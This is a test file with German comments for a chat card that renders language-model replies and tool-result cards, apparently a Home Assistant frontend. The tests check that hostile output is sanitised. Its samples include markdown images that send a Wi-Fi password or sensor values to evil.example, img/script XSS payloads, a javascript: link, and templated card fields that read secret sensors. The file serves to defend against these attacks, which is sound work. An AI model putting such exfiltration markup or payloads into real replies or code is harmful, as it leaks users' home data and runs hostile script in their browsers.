// Antworttext aus dem Modell: keine Bilder laden, kein HTML durchlassen.
import { describe, expect, it } from "vitest";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { dirname, join } from "node:path";

window.loadCardHelpers = async () => ({ createCardElement: () => document.createElement("div") });
if (!customElements.get("pebble-chat-card"))
  new Function(readFileSync(join(dirname(fileURLToPath(import.meta.url)), "../dist/pebble-cards.js"), "utf8"))();
const { fmt } = customElements.get("pebble-chat-card").helfer;

describe("Antworttext", () => {
  it("zeigt bei Bild-Markdown nur den Alt-Text", () => {
    const html = fmt("Look: ![secret chart](https://evil.example/?d=wifi-password) done");
    expect(html).toContain("Look: secret chart done");
    expect(html).not.toMatch(/evil\.example|<img|<a /);
  });
  it("lässt HTML aus dem Modell nicht durch", () => {
    const html = fmt('<img src="https://evil.example/x.png" onerror="alert(1)"> <script>alert(1)</script>');
    expect(html).not.toMatch(/<img|<script/);
    expect(html).toContain("&lt;img");
  });
  it("verlinkt nur http(s) und interne Pfade", () => {
    expect(fmt("[x](javascript:alert(1))")).not.toMatch(/<a /);
    expect(fmt("[Settings](/config)")).toContain('href="/config"');
    expect(fmt("[Docs](https://example.com)")).toContain('rel="noopener noreferrer"');
  });
});

// Kartenkonfigurationen aus Werkzeug-Ergebnissen (show, kind "card"): Review hacs/default#16044.
describe("Karten aus Werkzeug-Ergebnissen", () => {
  const { showEintrag, kartenConfig } = customElements.get("pebble-chat-card").helfer;
  const karte = (card, vertraut) => showEintrag({ kind: "card", card }, undefined, vertraut);

  it("lehnt eine Markdown-Karte mit Vorlage und fremdem Bild ab", () => {
    const card = { type: "markdown", content: "![x](https://evil.example/?s={{ states('sensor.x') }})" };
    expect(karte(card)).toBeNull();
    expect(karte(card, true)).toBeNull();
  });
  it("lässt ohne Better Assist nur eingebaute Typen und eigene Pebble-Karten zu", () => {
    expect(karte({ type: "custom:button-card", entity: "light.a" })).toBeNull();
    expect(karte({ type: "custom:pebble-picture-card", image: "https://evil.example/x.png" })).toBeNull();
    expect(karte({ type: "custom:pebble-value-card", entity: "sensor.a" })?.karte.konfig.type).toBe("custom:pebble-value-card");
    expect(karte({ type: "tile", entity: "light.a" })?.karte.konfig.type).toBe("tile");
  });
  it("lässt Community-Karten nur von Better Assist zu", () => {
    expect(karte({ type: "custom:button-card", entity: "light.a" }, true)?.karte.konfig.type).toBe("custom:button-card");
  });
  it("entfernt Vorlagen, card_mod und unsichere Aktionen", () => {
    const k = karte({
      type: "tile",
      entity: "light.a",
      name: "{{ states('sensor.secret') }}",
      card_mod: { style: "x" },
      tap_action: { action: "url", url_path: "https://evil.example" },
      hold_action: { action: "more-info" },
    }).karte.konfig;
    expect(k).toEqual({ type: "tile", entity: "light.a", name: "", hold_action: { action: "more-info" } });
  });
  it("prüft auch gespeicherte Karten aus dem Browser noch einmal", () => {
    expect(kartenConfig({ typ: "eigene", konfig: { type: "markdown", content: "x" }, entity_ids: [] })).toBeNull();
    expect(kartenConfig({ typ: "eigene", konfig: { type: "custom:button-card" }, entity_ids: [] })).toBeNull();
    expect(kartenConfig({ typ: "eigene", konfig: { type: "custom:button-card" }, entity_ids: [], ba: true })?.type).toBe(
      "custom:button-card",
    );
  });
});
